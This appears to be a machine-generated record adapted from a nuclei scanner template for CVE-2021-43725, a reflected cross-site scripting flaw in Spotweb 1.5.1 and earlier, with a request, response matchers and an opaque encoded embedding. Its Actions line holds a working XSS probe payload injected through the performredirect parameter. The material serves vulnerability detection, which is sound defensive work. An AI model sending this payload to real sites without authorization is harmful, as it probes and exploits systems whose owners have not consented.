# Slot: ba3429ade7a5ffe1
## Domain
security/nuclei/medium

## Invariant
Spotweb <= 1.5.1 - Cross Site Scripting (Reflected)

## Context
tags: cve, cve2021, xss, spotweb, unauth, spotweb_project, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-43725.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?data[performredirect]=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E&page=login']

## Gate
- word part=body values=['value=""><script>alert(document.domain)</script>', 'name="data[performredirect]'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4Oz6CBr19Ab7Axn6CRICCvMXDQMKCgjh4wX84/PNBOzzBhMOAPX3EgcA5Qfw6gYNBAAR6/8L+fYREPMDAAPNFwgX++3vA/H27B4MGADv/fP5+f0JEgUEERwCCO8gAuf7HP76f/IK/PkW+fTmDQALAA7YDO/8+gcCCP4l+P8QCR72HQXw/f3+A/4FDfn//Pz4/Rv+FPfsBCXn+ucI+/oFAA779DADxfcWCwPt9v/u//v1D/8QBvDhJ/vt9QANDu3s6f0aFAD/DuopDwED8Ar48/0L9fkE+e/0+hcgDN739Ifu/wz+5f0BAgwlD/zd9AQP4PT5B+0D9hn1Mw0CAAcCENz+CwkIBQP57APjBvn2+Bb/A/oAIf38/AgD9RX59/kMEwzwIAf5GQwG8//59/gGHf7+BQwY/vkPAPnt5PER8ZT0/Rn+9xLt2xEACgT/ARQV+AIABwI9EgUK8ggbBugBFwgCCAHvDO7w+wIGB/kPAQvx9gvy/BEJAv7s9Qr/DgH1

## Metadata
- source: marked
- severity: medium
